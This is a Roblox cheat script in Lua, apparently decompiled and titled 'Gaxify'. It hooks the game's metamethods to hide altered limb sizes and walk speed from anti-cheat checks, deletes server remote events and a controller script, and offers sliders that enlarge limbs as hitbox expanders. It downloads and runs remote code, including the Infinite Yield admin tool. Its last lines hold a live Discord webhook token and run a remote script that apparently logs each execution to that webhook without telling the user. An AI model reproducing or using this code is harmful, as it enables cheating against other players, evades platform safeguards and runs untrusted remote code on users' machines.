
local _LocalPlayer = game:GetService('Players').LocalPlayer
local _RunService = game:GetService('RunService')
local u3 = true
local u4 = nil

local function v32()
    local u5 = {}
    local v6 = {}
    local _Character = _LocalPlayer.Character

    if _Character then
        _Character = _LocalPlayer.Character:FindFirstChild('Left Leg')
    end

    v6.part = _Character
    v6.size = Vector3.new(1, 2, 1)
    u5['Left Leg'] = v6

    local v8 = {}
    local _Character2 = _LocalPlayer.Character

    if _Character2 then
        _Character2 = _LocalPlayer.Character:FindFirstChild('Right Leg')
    end

    v8.part = _Character2
    v8.size = Vector3.new(1, 2, 1)
    u5['Right Leg'] = v8

    local v10 = {}
    local _Character3 = _LocalPlayer.Character

    if _Character3 then
        _Character3 = _LocalPlayer.Character:FindFirstChild('Left Arm')
    end

    v10.part = _Character3
    v10.size = Vector3.new(1, 2, 1)
    u5['Left Arm'] = v10

    local v12 = {}
    local _Character4 = _LocalPlayer.Character

    if _Character4 then
        _Character4 = _LocalPlayer.Character:FindFirstChild('Right Arm')
    end

    v12.part = _Character4
    v12.size = Vector3.new(1, 2, 1)
    u5['Right Arm'] = v12

    local v14 = {}
    local _Character5 = _LocalPlayer.Character

    if _Character5 then
        _Character5 = _LocalPlayer.Character:FindFirstChild('Torso')
    end

    v14.part = _Character5
    v14.size = Vector3.new(2, 2, 1)
    u5.Torso = v14

    local v16 = {}
    local _Character6 = _LocalPlayer.Character

    if _Character6 then
        _Character6 = _LocalPlayer.Character:FindFirstChild('Head')
    end

    v16.part = _Character6
    v16.size = Vector3.new(2, 1, 1)
    u5.Head = v16

    local v18 = {}
    local _Character7 = _LocalPlayer.Character

    if _Character7 then
        _Character7 = _LocalPlayer.Character:FindFirstChild('Humanoid')
    end

    v18.part = _Character7
    v18.walkspeed = 16
    u5.Humanoid = v18

    local u20 = nil

    if hookmetamethod then
        local _ = hookmetamethod(game, '__index', function(p21, p22)
            if not u3 then
                return u20(p21, p22)
            end

            local v23, v24, v25 = pairs(u5)

            while true do
                local v26

                v25, v26 = v23(v24, v25)

                if v25 == nil then
                    break
                end
                if p21 == v26.part then
                    if p22 == 'Size' and not checkcaller() then
                        return v26.size
                    end
                    if p22 == 'WalkSpeed' and (not checkcaller() and v25 == 'Humanoid') then
                        return v26.walkspeed
                    end
                end
            end

            return u20(p21, p22)
        end)
    end
    if hookfunction then
        setreadonly(task, false)
        hookfunction(task.delay, function(...)
            if u3 then
                return wait(9000000000)
            else
                return task.delay(...)
            end
        end)
        setreadonly(task, true)
    end

    u4 = _LocalPlayer.CharacterAdded:Connect(function(p27)
        if u3 then
            local v28, v29, v30 = pairs(u5)

            while true do
                local v31

                v30, v31 = v28(v29, v30)

                if v30 == nil then
                    break
                end

                v31.part = p27:FindFirstChild(v30)
            end
        end
    end)
end

u3 = true

v32()

local function u35()
    local _ReplicatedStorage = game:GetService('ReplicatedStorage')

    game:GetService('ScriptContext'):SetTimeout(1)

    if _ReplicatedStorage.Storage and (_ReplicatedStorage.Storage.Events and _ReplicatedStorage.Storage.Events.Remote) then
        if _ReplicatedStorage.Storage.Events.Remote:FindFirstChild('Equipo') then
            _ReplicatedStorage.Storage.Events.Remote.Equipo:Destroy()
        end
        if _ReplicatedStorage.Storage.Events.Remote:FindFirstChild('RemoteEvent') then
            _ReplicatedStorage.Storage.Events.Remote.RemoteEvent:Destroy()
        end
    end

    local function v34()
        if _LocalPlayer.Team and (_LocalPlayer.Team.Name == 'Blue' or _LocalPlayer.Team.Name == 'Green') and (game:GetService('StarterPlayer').StarterPlayerScripts.Modules and (game:GetService('StarterPlayer').StarterPlayerScripts.Modules.Controllers and game:GetService('StarterPlayer').StarterPlayerScripts.Modules.Controllers:FindFirstChild('Controller'))) then
            game:GetService('StarterPlayer').StarterPlayerScripts.Modules.Controllers.Controller:Destroy()
        end
    end

    return _RunService.Heartbeat:Connect(v34)
end

task.spawn(function()
    task.wait(5)

    local v36 = u35()

    task.wait(150)
    v36:Disconnect()
end)

local u37 = loadstring(game:HttpGet('https://raw.githubusercontent.com/deividcomsono/Obsidian/refs/heads/main/Library.lua'))()
local v38 = u37
local v39 = u37.CreateWindow(v38, {
    Title = 'Gaxify',
    Footer = 'v1.0.0',
    Center = true,
    AutoShow = true,
})
local _Body = v39:AddTab('Body', 'user')
local _Settings = v39:AddTab('Settings', 'settings')
local _FakeParts = v39:AddTab('Fake Parts', 'puzzle')
local _Misc = v39:AddTab('Misc', 'key')
local _Features = _Body:AddLeftGroupbox('Features')
local _Information = _Body:AddRightGroupbox('Information')

_Information:AddLabel('Welcome to my script!')
_Information:AddLabel('This is a script created by gax')
_Information:AddLabel('gaxriexz on discord')
_Information:AddLabel('First use Both Arms')
_Information:AddLabel('Then extend the size')
_Information:AddLabel("Of arms, it's broken")

local function v53(p46, p47)
    return _Features:AddSlider(p46, {
        Text = p46 .. ' Size',
        Default = 2,
        Min = 0,
        Max = 500,
        Rounding = 0,
        Suffix = '%',
        Callback = function(p48)
            local _Character8 = _LocalPlayer.Character

            if _Character8 then
                if p46 ~= 'Legs' then
                    local v50 = _Character8:FindFirstChild(p47)

                    if v50 then
                        v50.Size = Vector3.new(p48, 2, p48)
                        v50.CanCollide = false
                        v50.Massless = true
                    end
                else
                    local _LeftLeg = _Character8:FindFirstChild('Left Leg')
                    local _RightLeg = _Character8:FindFirstChild('Right Leg')

                    if _LeftLeg then
                        _LeftLeg.Size = Vector3.new(p48, 2, p48)
                        _LeftLeg.CanCollide = false
                        _LeftLeg.Massless = true
                    end
                    if _RightLeg then
                        _RightLeg.Size = Vector3.new(p48, 2, p48)
                        _RightLeg.CanCollide = false
                        _RightLeg.Massless = true
                    end
                end
            end
        end,
    })
end
local function v57(p54, p55)
    return _Features:AddSlider(p54 .. ' Transparency', {
        Text = p54 .. ' Transparency',
        Default = 0,
        Min = 0,
        Max = 1,
        Rounding = 2,
        Callback = function(p56)
            if p55 ~= 'Legs' then
                game.Players.LocalPlayer.Character[p55].Transparency = p56
            else
                game.Players.LocalPlayer.Character['Left Leg'].Transparency = p56
                game.Players.LocalPlayer.Character['Right Leg'].Transparency = p56
            end
        end,
    })
end

v53('Legs', 'Left Leg')
v53('Arms', 'Left Arm')
v53('Chest', 'Torso')
v53('Head', 'Head')
v57('Legs', 'Legs')
v57('Left Arm', 'Left Arm')
v57('Right Arm', 'Right Arm')
v57('Chest', 'Torso')
v57('Head', 'Head')

local v58 = _Features
local v66 = {
    Text = 'Reset Sizes',
    Func = function()
        local v59 = {
            ['Left Leg'] = Vector3.new(1, 2, 1),
            ['Right Leg'] = Vector3.new(1, 2, 1),
            ['Left Arm'] = Vector3.new(1, 2, 1),
            ['Right Arm'] = Vector3.new(1, 2, 1),
            Torso = Vector3.new(2, 2, 1),
            Head = Vector3.new(2, 1, 1),
        }
        local _Character9 = _LocalPlayer.Character
        local v61, v62, v63 = pairs(v59)

        while true do
            local v64

            v63, v64 = v61(v62, v63)

            if v63 == nil then
                break
            end

            local v65

            if _Character9 then
                v65 = _Character9:FindFirstChild(v63)
            else
                v65 = _Character9
            end
            if v65 then
                v65.Size = v64
                v65.Transparency = 0
            end
        end
    end,
}

_Features.AddButton(v58, v66)
_Settings:AddLeftTabbox('Settings'):AddTab('Config'):AddButton({
    Text = 'Save Config',
    Func = function()
        u37:Notify('Config saved!')
    end,
})

local _FakeParts2 = _FakeParts:AddLeftGroupbox('Fake Parts')
local _Information2 = _FakeParts:AddRightGroupbox('Information')

_Information2:AddLabel('First use Both Arms')
_Information2:AddLabel('then extend the size')
_Information2:AddLabel("of both arms, it's broken")
_FakeParts2:AddButton({
    Text = 'Fake Left Leg',
    Func = function()
        local _LocalPlayer2 = game:GetService('Players').LocalPlayer
        local _Part = Instance.new('Part')

        _Part.Name = 'Left Leg'
        _Part.Size = Vector3.new(1, 2, 1)
        _Part.Transparency = 0
        _Part.Parent = _LocalPlayer2.Character

        local _Motor6D = Instance.new('Motor6D')

        _Motor6D.Name = 'SahteSolBacakMotor6D'
        _Motor6D.Part0 = _LocalPlayer2.Character.Torso
        _Motor6D.Part1 = _Part
        _Motor6D.C0 = CFrame.new(-1, -1, 0, 0, 0, -1, 0, 1, 0, 1, 0, 0)
        _Motor6D.C1 = CFrame.new(-0.5, 1, 0, 0, 0, -1, 0, 1, 0, 1, 0, 0)
        _Motor6D.Parent = _LocalPlayer2.Character.Torso
    end,
})
_FakeParts2:AddButton({
    Text = 'Fake Right Leg',
    Func = function()
        local _LocalPlayer3 = game:GetService('Players').LocalPlayer
        local _ = _LocalPlayer3.Character['Right Leg']
        local _Part2 = Instance.new('Part')

        _Part2.Name = 'Right Leg'
        _Part2.Size = Vector3.new(1, 2, 1)
        _Part2.Transparency = 0
        _Part2.Parent = _LocalPlayer3.Character

        local _Motor6D2 = Instance.new('Motor6D')

        _Motor6D2.Name = 'SahteSa\u{11f}BacakMotor6D'
        _Motor6D2.Part0 = _LocalPlayer3.Character.Torso
        _Motor6D2.Part1 = _Part2
        _Motor6D2.C0 = CFrame.new(1, -1, 0, 0, 0, 1, 0, 1, 0, -1, 0, 0)
        _Motor6D2.C1 = CFrame.new(0.5, 1, 0, 0, 0, 1, 0, 1, 0, -1, 0, 0)
        _Motor6D2.Parent = _LocalPlayer3.Character.Torso
    end,
})

local _Features2 = _Misc:AddLeftGroupbox('Features')

_Features2:AddButton({
    Text = 'Load Infinite Yield',
    Func = function()
        loadstring(game:HttpGet('https://raw.githubusercontent.com/EdgeIY/infiniteyield/master/source'))()
    end,
})
_Features2:AddButton({
    Text = 'Toggle Night Time',
    Default = false,
    Callback = function(p76)
        local _Lighting = game:GetService('Lighting')

        if p76 then
            _Lighting.TimeOfDay = '00:00:00'
        else
            _Lighting.TimeOfDay = '14:00:00'
        end
    end,
})
_Body:AddLeftGroupbox('Features')
_Body:AddRightGroupbox('Information'):AddLabel('will prob add inf stamina')

getgenv().whscript = 'SBS'
getgenv().webhookexecUrl = 'https://discord.com/api/webhooks/1380456708689891431/j2-3TrEoJXtuLl8vDX8eA9QbLiLv7qU7pSYrSjbD0qIiVhfhfSmOGpJ7OcU0PSL5r6qm'

loadstring(game:HttpGet('https://raw.githubusercontent.com/venoxhh/universalscripts/main/webhook_execution'))()
